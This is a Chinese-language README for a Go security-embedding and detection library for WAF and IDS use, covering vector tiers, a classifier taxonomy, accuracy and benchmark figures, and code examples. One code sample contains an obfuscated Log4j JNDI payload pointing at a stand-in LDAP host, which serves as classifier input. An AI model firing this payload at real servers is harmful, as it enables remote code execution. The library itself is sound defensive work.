# secvec (v2)

`secvec`（`github.com/yaklang/secvec`）是一个**基于 [`github.com/yaklang/minirehs`](https://github.com/yaklang/minirehs)（C99 16-bucket Fat Teddy SIMD + Glushkov 位并行 `BackendMVS` + Go 原生 `minirehs/ragel` 算子链组合子编译器）、单协程确定性串行执行、高可解释**的安全载荷、超长文档、HTTP 交互与底层传输流量向量化（Security Embedding）及轻量级分类学习引擎。

它无需任何深度学习或外部推理框架（无 ONNX / Python 运行时，仅在 `CGO_ENABLED=1` 下静态编译链接 `minirehs` 与 `go-pcre2-lite`），专为实时 WAF、IDS/NDR 流量探针、MITM 代理审计、富文本/代码平台防夹带与 AI 黑客防护打造：将任意长度参数/长文档 Payload、HTTP Request/Response 双向报文及 L4/TLS/DNS/会话时序遥测统一编码进**协议栈三层嵌套套娃向量空间**：

$$\text{PVec}(64) \subset \text{PVec2x}(128) \subset \text{PVec4x}(256)$$

支持**零截断语法感知分段扫描（`SplitSegments` + `AnalyzeDocument`）、单遍编译态算子链深度与二级转移频谱、多分辨率串行漏斗（`CascadeFunnel`）、上下文感知消误报、CWE / MITRE ATT&CK 分类、纯 Go 模型训练与动态升降级（`Downgrade`/`Upgrade`）、`.svmodel`（v2/v1 兼容）导出重载、免重训小样本增量学习以及无监督自动聚类打标**。

---

## 核心特性（v2 + `minirehs/ragel` 编译态架构）

- **`CGO_ENABLED=1` 单遍 SIMD/MVS 自动机引擎（零截断、零 `countSubstrings` 循环）**：
  - 彻底废除 `1024B` 头尾截断盲区：通过零拷贝语法感知分段器 `SplitSegments` 与 `minirehs/ragel` 单遍编译态程序，在 `< 400µs`（`0 allocs/op`）内完成 `32KB` 长文档全扫，并在 `< 15µs` 内完成短载荷向量化+分类推理；
  - 内联围栏状态门控（```` ``` ```` / `~~~` / `<code>` / `<pre>`）在同一次自动机扫描中区分**文章代码块教学示例**与**非围栏真实夹带攻击（Needle-in-a-Haystack）**，精确返回异常段落字节区间 `[ByteStart, ByteEnd)`。
- **协议栈三层套娃向量与严格前缀恒等**：
  - **`PVec` (`[64]float32`，兼容 v1 别名 `Vec64`)**：`[0..63]` L7 核心 Payload 层（含 3 遍按需 URL/HTML/JSON/Unicode/MySQL 内联注释/Log4j `${lower:...}` 展开、双路 Base64 内窥解码、44 条 `minirehs/ragel` 攻击算子链与二级算子转移频谱）。
  - **`PVec2x` (`[128]float32`)**：在 `PVec` 后扩展 `[64..87]` 细分漏洞子原语（含恶意 Packer/JSFuck/无字母 WebShell、原型链污染 `__proto__` 与格式化串 `%n%n`）+ **6 维高精度业务降误报抑制器（自然散文、`.min.js`/`_0x` 前端压缩混淆 JS、多语言工程源码、Markdown 技术文章与 CMS 富文本 HTML、合规 URL/邮箱、配平 JSON/签名 JWT）**，以及 `[88..127]` **HTTP 应用协议与 WAF 交互层**。
  - **`PVec4x` (`[256]float32`)**：在 `PVec2x` 后扩展 `[128..191]` **L4 传输分片/微 Chunk 拆分/TCP 慢速耗尽/TLS 指纹与 DGA 域名/C2 抖动心跳/AI 黑客推理停顿节奏/DNS 隐蔽隧道/Redis-JRMP-SMB 原生二进制魔数 + 实时 NDR 高频攻击源锁定层（`[176..183]`）**，以及 `[192..255]` **64 桶多尺度字节与跳字（Skip-gram）宽幅全息指纹**。
  - **比特级前缀恒等（Tier-Local Scaling）**：每个 64 维层块独立计算与块内定标，`p4x.To2x() == p2x`、`p2x.ToPVec() == pvec` 乃至归一化后的 `u4x.To2x() == u2x` 均满足**比特级恒等**；`pvec.Upgrade2x()` / `Upgrade4x()` 自动零填充正交子空间并将未采集协议存在掩码位置 `0`。
- **实时 WAF + NDR 攻击源归因（`FlowAnalysisReport.Attacker` —— 找出“谁在攻击”）**：自动融合 L7 载荷命中、HTTP WAF 绕过/回显闭环与 256d 会话高频遥测，精准锁定 `WAFExploitActor`、`HighFreqScanner`、`BruteForceActor`、`WebShellImplant`、`StealthAIAgent`、`RawProtoIntruder` 等攻击者角色，同时对 **50+ RPS 的正常 SPA 浏览器静态资源突发与高并发内部微服务保持 0% 误拦**。
- **全透明可解释性白皮书**：哪些维度人类可直读（`whitebox`）、哪些是半可解释转移频谱（`greybox`）、哪些是机器全息指纹（`opaque`）及每一维的数学公式均完整记录在 **[`docs/DIMENSIONS.md`](./docs/DIMENSIONS.md)** 中，并由单元测试 `TestDimensionDocSync` 自动强制同步。
- **万级真实正负样本与野生盲测套件（11,033 条野生基准 + 5,454 条主套件）**：**[`examples/`](./examples/)** 目录内置真实生产 `.min.js` 前端包（`256B ~ 64KB`）、多语言工程源码、含漏洞示例围栏的安全技术长文、`5KB ~ 48KB` 长文夹带攻击以及 `SecLists` / `PayloadsAllTheThings` / `OWASP CRS` / `nuclei-templates` CVE 盲测集，配套 5 个可直接 `CGO_ENABLED=1 go run` 的实战程序。
- **动态维度模型与套娃训练器**：
  - 支持 `64 / 128 / 256` 动态维度混合分类器（层内独立 Fisher 判别加权 + 类内多原型球面 K-Means++ + Hard-Negative Focal Loss + 套娃前缀联合正则 MLP + 温度校准）；
  - 支持 `Model.Downgrade(64)` 无损裁剪边缘极速初筛模型、`Model.Upgrade(256)` 零填充扩展高阶协议维度继续增量学习；
  - `.svmodel v2` 紧凑 Gzip + SHA-256 校验模型格式，**100% 向后兼容读取 v1 `.svmodel`**。

---

## 安装

```bash
go get github.com/yaklang/secvec
```

---

## 256 维三层套娃可解释性分布总览

> 逐维完整算法、抗绕过细节与公式推导请阅读：**[`docs/DIMENSIONS.md`（256 维可解释性标注与算法白皮书）](./docs/DIMENSIONS.md)**

| 向量类型 | 维度范围 | 覆盖协议栈层级 | 白盒直读 (`whitebox`) | 灰盒频谱 (`greybox`) | 机器指纹 (`opaque`) | 白盒可解释占比 | SQ8 量化体积 |
| --- | --- | --- | --- | --- | --- | --- | --- |
| **`PVec` (`Vec64`)** | `[0..63]` (64d) | L7 核心 Payload 层 | **40 维** (`[0..39]`) | **8 维** (`[40..47]`) | **16 维** (`[48..63]`) | **62.5%** | **64 B** |
| **`PVec2x`** | `[0..127]` (128d) | `PVec` + 代码/JS/文章抑制器 + HTTP WAF 交互层 | **92 维** (`+52`：`[64..83]`, `[88..119]`) | **8 维** (`+0`) | **28 维** (`+12`：`[84..87]`, `[120..127]`) | **71.9%** | **128 B** |
| **`PVec4x`** | `[0..255]` (256d) | `PVec2x` + L4/TLS/NDR 高频攻击源锁定 + 宽桶全息层 | **148 维** (`+56`：`[128..183]`) | **16 维** (`+8`：`[184..191]`) | **92 维** (`+64`：`[192..255]`) | **57.8%** | **256 B** |

---

## Holdout 泛化精度与万级真实代码 / JS 混淆 / 文章 / CVE 盲测（16,488 条全套样本）

### 1. 标准零模板重叠 Holdout 基准评测

涵盖多态编码绕过攻击、JSFuck/Packer/原型链污染/格式化串，以及 `.min.js` 前端压缩包、`_0x` 商业混淆代码、多语言工程源码、安全教程文章、CMS 富文本 HTML、高并发 SPA 浏览器（`60+ RPS`）与高并发内部微服务（`80 RPS`）难负例：

| 评测模型与维度层级 | Holdout 样本数 | 总体准确率 (Acc) | 全类 Macro-F1 | 攻击类 Macro-F1 | 正常样本误报率 (Benign FPR) | 高迷惑难负例误报率 (Hard-Neg FPR) |
| --- | --- | --- | --- | --- | --- | --- |
| **`Matryoshka PVec2x (128d)`（默认预置）** | 518 | **99.81%** | **0.9979** | **1.0000** | **0.00%** (0/170) | **0.00%** (0/90) |
| **`Standalone PVec (64d)`（边缘极速初筛）** | 518 | **97.30%** | **0.9674** | **0.9789** | **0.00%** (0/170) | **0.00%** (0/90) |
| **`Full-Stack PVec4x (256d)`** | 518 | **96.91%** | **0.9684** | **0.9848** | **0.59%** (1/170) | **1.11%** (1/90) |
| **`HTTP RequestClass (128d)`** | 420 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/340) | — |
| **`HTTP ResponseClass (128d)`** | 210 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/150) | — |
| **`HTTP TrafficClass (128d)`** | 210 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/90) | — |
| **`Transport WireClass (256d, 9 类)`** | 66 | **100.00%** | **1.0000** | **1.0000** | **0.00%** (0/18) | **0.00%** (0/18) |

### 2. 11,033 条真实野生 GitHub / CVE 与生产 `.min.js` / 源码 / 长文章盲测（`examples/04_wild_github_audit`）

在完全未参与训练、严格按源文件哈希隔离的 `wild_holdout` 盲测集（`3,554` 条：`1,709` 条野生攻击 + `1,845` 条真实复杂负样本）上：
- **真实复杂负样本全分项 `< 0.5%` 超低误报（`SensitivityBalanced`，总体误报率仅 `0.16%`，`3 / 1,845`；三大高难体裁合计误报率 `0.23% < 0.5%`）**：
  - `source_code`（`430` 条多语言 Go/TS/Python/Java/C99/SQL-DDL/YAML 源码文件）：**`0 / 430` 误报（`0.00%` FPR）**；
  - `tech_article`（`351` 篇含 ```` ``` ```` 漏洞复现代码块的中英文安全研究博客与 HTML 长文）：仅 `1 / 351` 误报（**`0.28%` FPR `< 0.5%`**）；
  - `minified_js`（`542` 条真实生产 `.min.js` / Webpack / Vite / UMD / CodeMirror 打包产物）：仅 `2 / 542` 误报（**`0.37%` FPR `< 0.5%`**）；
  - `structured`（`372` 条大型 OpenAPI / JSON / GraphQL / JWT 报文）与 `prose`（`150` 条自然语句）：**`0 / 522` 误报（`0.00%` FPR）**。
- **长文夹带攻击检出率与偏移定位率（`5KB ~ 48KB` 中后段非围栏注入，`N=200`）**：**`98.50%` 威胁召回率（`197 / 200`）**、**`98.00%` 字节区间精准定位率（`196 / 200`）**，通过 `AnalyzeDocument` 输出异常段落起止字节偏移 `[ByteStart, ByteEnd)` 与主导算子链名称。
- **未见野生攻击总体威胁召回率**：**`90.05%`（`1,539 / 1,709`）**，其中 `AtkJNDI` **`100.00%`**、`AtkNoSQLiLDAPi` **`100.00%`**、`AtkCRLF` **`100.00%`**、`AtkPathTraversal` **`98.34%`**、`AtkSSRF` **`95.95%`**、`AtkSSTI` **`95.51%`**、`AtkXSS` **`93.21%`**、`AtkXXE` **`92.00%`**。

---

## 快速上手

> 完整可运行代码与真实数据集请直接体验：**[`examples/`](./examples/README.md)**
> - `CGO_ENABLED=1 go run ./examples/01_explain_tiers`
> - `CGO_ENABLED=1 go run ./examples/02_train_and_eval`
> - `CGO_ENABLED=1 go run ./examples/03_http_and_wire_pipeline`
> - `CGO_ENABLED=1 go run ./examples/04_wild_github_audit -split=wild_holdout`
> - `CGO_ENABLED=1 go run ./examples/05_long_doc_and_waf_ndr`

### 1. 三层套娃向量计算、白盒解释与跨档攻击判别

```go
package main

import (
	"fmt"
	"github.com/yaklang/secvec"
)

func main() {
	payload := "${${lower:j}ndi:${lower:l}dap://198.51.100.8:1389/Exploit}"
	p1 := secvec.EmbedPayloadString(payload)   // 64d PVec
	p2 := secvec.EmbedPayload2xString(payload) // 128d PVec2x
	p4 := secvec.EmbedPayload4xString(payload) // 256d PVec4x

	// 严格比特级前缀恒等: true, true
	fmt.Println("Prefix Identity:", p4.To2x() == p2, p2.ToPVec() == p1)
	fmt.Println("白盒摘要:", p2.FormatSummary(5))

	// 128d 预置模型无缝兼容 64d / 128d / 256d 输入，也可一键 Downgrade(64)
	pm, _ := secvec.DefaultPayloadModel()
	pred := pm.Predict2x(p2)
	fmt.Printf("判定=%s Attack=%v Conf=%.3f CWE=%s ATT&CK=%s\n",
		pred.Label, pred.IsAttack, pred.Confidence, pred.Meta.CWE, pred.Meta.AttackID)
	for _, d := range pred.TopDrivers {
		fmt.Printf("  [Tier-%d d=%d] %s(%s)=%.2f contrib=%.2f\n",
			d.Tier, d.Index, d.Name, d.CNName, d.Value, d.Contribution)
	}
}
```

### 2. 全栈串行漏斗管线（`64d -> 128d 上下文消误报 -> 256d 传输层威胁`）

```go
eng, _ := secvec.NewDefaultEngine()

// 同时传入原始 HTTP 请求、响应与可选的 L4/TLS/DNS/会话时序 WireInput
rep := eng.AnalyzeFullStack(rawReqBytes, rawRespBytes, secvec.FlowMeta{LatencyMs: 25}, wireInput)

fmt.Println("HTTP 请求角色:", rep.RequestVerdict.Label)
fmt.Println("HTTP 响应定性:", rep.ResponseVerdict.Label, rep.ResponseVerdict.Meta.CWE)
fmt.Println("HTTP 双向流量:", rep.TrafficVerdict.Label)
if rep.Vec4x != nil {
	fmt.Println("L4/TLS/时序定性:", rep.WireVerdict.Label, rep.WireVerdict.Confidence)
}
// 实时 WAF + NDR 攻击源锁定 ("找出谁在攻击")
if rep.Attacker.IsAttacker {
	fmt.Printf("锁定攻击源: Role=%s Score=%.2f HighFreq=%v SpoofedUA=%v Reasons=%v\n",
		rep.Attacker.Role, rep.Attacker.Score, rep.Attacker.HighFrequency, rep.Attacker.SpoofedClient, rep.Attacker.Reasons)
}
for _, hit := range rep.ParamHits {
	fmt.Printf("恶意参数 [%s:%s] -> %s (%s / %s, conf=%.2f)\n",
		hit.Location, hit.Name, hit.Verdict.Label, hit.Verdict.Meta.CWE, hit.Verdict.Meta.AttackID, hit.Verdict.Confidence)
}
```

### 3. 模型从零训练、动态升降级、在线增量学习与 `.svmodel` 持久化

```go
// 1. 纯 Go 训练 128d 套娃分类器（含难负例 Focal Loss 与温度校准）
cfg := secvec.DefaultTrainConfig(secvec.SpacePayload)
cfg.InputDim = secvec.DimPVec2x
model, _ := secvec.Train(trainSamples, cfg)

// 2. 动态裁剪为 64d 边缘初筛模型，或升级为 256d 全栈模型
edge64, _ := model.Downgrade(secvec.DimPVec)
full256, _ := model.Upgrade(secvec.DimPVec4x)
_, _ = edge64, full256

// 3. 免重训毫秒级增量吸收新型漏洞家族并导出带 SHA-256 校验的 .svmodel
_ = model.LearnIncrementalSlice(secvec.ClassMeta{
	Name: "CustomZeroDay_RCE", IsAttack: true, Severity: 4, CWE: "CWE-94", AttackID: "T1190",
}, [][]float32{newExploitVec2x[:]}, 2)
_ = model.SaveFile("custom_v2.svmodel")
```

---

## 预置四层分类体系一览

1. **`PayloadClass`（16 类攻击向量 + 9 类正交正常形态锚点，直出 CWE & MITRE ATT&CK）**：
   - `AtkSQLi` (`CWE-89`)、`AtkXSS` (`CWE-79`)、`AtkCMDi` (`CWE-78`)、`AtkPathTraversal` (`CWE-22`)、`AtkSSTI` (`CWE-1336`)、`AtkSSRF` (`CWE-918`)、`AtkDeserialization` (`CWE-502`)、`AtkJNDI` (`CWE-917`)、`AtkXXE` (`CWE-611`)、`AtkCodeWebShell` (`CWE-94`)、`AtkNoSQLiLDAPi` (`CWE-943`)、`AtkCRLF` (`CWE-113`)、`AtkOpenRedirect` (`CWE-601`)、`AtkAuthTamper` (`CWE-287`)、`AtkPromptInjection` (`CWE-1427`)、`SuspiciousObfuscation` (`CWE-693`)
   - 正常锚点：`BenignNumeric`、`BenignAlphaIdent`、`BenignHashUUID`、`BenignTokenB64`、`BenignStructured`、`BenignURIPath`（兼容 `BenignContact` 别名）、`BenignCodeJS`（生产 `.min.js`/`_0x` 混淆包与多语言源码）、`BenignMarkupDoc`（技术长文与干净 CMS 富文本 HTML）、`BenignNaturalText`
2. **HTTP 应用交互层（`128d PVec2x`）**：
   - `RequestClass`：`ReqAuthLogin`、`ReqAdminControl`、`ReqDataQuery`、`ReqBulkExport`、`ReqFileUpload`、`ReqDebugMetadata`、`ReqWebhookRPC`、`ReqStaticAsset`
   - `ResponseClass`：`RespNormalAPI`、`RespNormalPage`、`RespAuthDenied`、`RespBizError`、`RespStackTraceLeak`、`RespSecretConfigLeak`、`RespDirListing`、`RespCmdEcho`、`RespAbnormalDump`
   - `TrafficClass`：`TfcNormalUser`、`TfcNormalAPIClient`、`TfcReconScan`、`TfcCredentialBrute`、`TfcExploitBlocked`、`TfcExploitSucceeded`、`TfcSensitiveLeak`、`TfcAIAgentProbe`
3. **传输 / TLS / 会话时序 / 高频攻击源层（`256d PVec4x WireClass`，9 类）**：
   - `WireNormal`（含高 QPS 正常 SPA 浏览器与高并发微服务）、`WireFragmentBypass`（TCP 微小分片/微 Chunk 拆分绕过）、`WireC2Beacon`（低抖动周期心跳/DGA/自签 TLS）、`WireDNSTunnel`（高熵长标签 DNS 隐蔽隧道）、`WireSlowDoS`（Slowloris/极小窗口连接耗尽）、`WireRawProtoExploit`（Redis RESP/Java JRMP/JDWP/SMB/SOCKS 原生流利用）、`WireReconSweep`（高频 SYN/RST 或高 4xx 横向测绘）、`WireHighFreqFuzzer`（同端点高频参数变异 Fuzz / 跨 CWE 爆破 / 伪造浏览器 UA+自动化 TLS 风暴）、`WireAIAgentSession`（大模型推理停顿 + 隐藏线索精准追击）

---

## 吞吐量、带宽与体积基准（Apple Silicon arm64, `CGO_ENABLED=1`）

```text
BenchmarkShort512EmbedAndPredict  11,173 ns/op  849 B/op    2 allocs/op   (~89,500 QPS/core, <15µs)
BenchmarkLong32KBDocumentScan    396,481 ns/op   82.17 MB/s 0 B/op 0 allocs/op (<400µs, 零截断全扫)
BenchmarkEmbedPVec64              12,745 ns/op    0 B/op    0 allocs/op   (~78,400 vec/s/core)
BenchmarkEmbedPVec2x128           12,756 ns/op    0 B/op    0 allocs/op   (~78,400 vec/s/core)
BenchmarkEmbedWire4x256           10,963 ns/op   19.06 MB/s               (~91,200 vec/s/core)
BenchmarkDissectHTTPFlow2x128     22,782 ns/op   13.21 MB/s               (~43,900 flows/s/core)
BenchmarkCascadeFunnelFastScalar   1,738 ns/op 1216 B/op    2 allocs/op  (~575,300 QPS/core)
```

- **水平扩展带宽折算**：单核标量漏斗初筛达 **`57.5 万 QPS`**（16 核无锁并行超 **`920 万 QPS`**）；单核短载荷向量化+推理平均 **`11.17 µs`**；`32KB` 长文档零截断分段全扫 **`396.5 µs`（`82.2 MB/s`，`0 allocs/op`）**。
- **内置全套 5 个预训练模型总体积**：合计约 **`298 KB`**（`payload` + `request` + `response` + `traffic` + `wire`，可通过 `CGO_ENABLED=1 go generate ./...` 一键确定性重训练并执行 Holdout 精度门禁校验）。

## License

MIT License
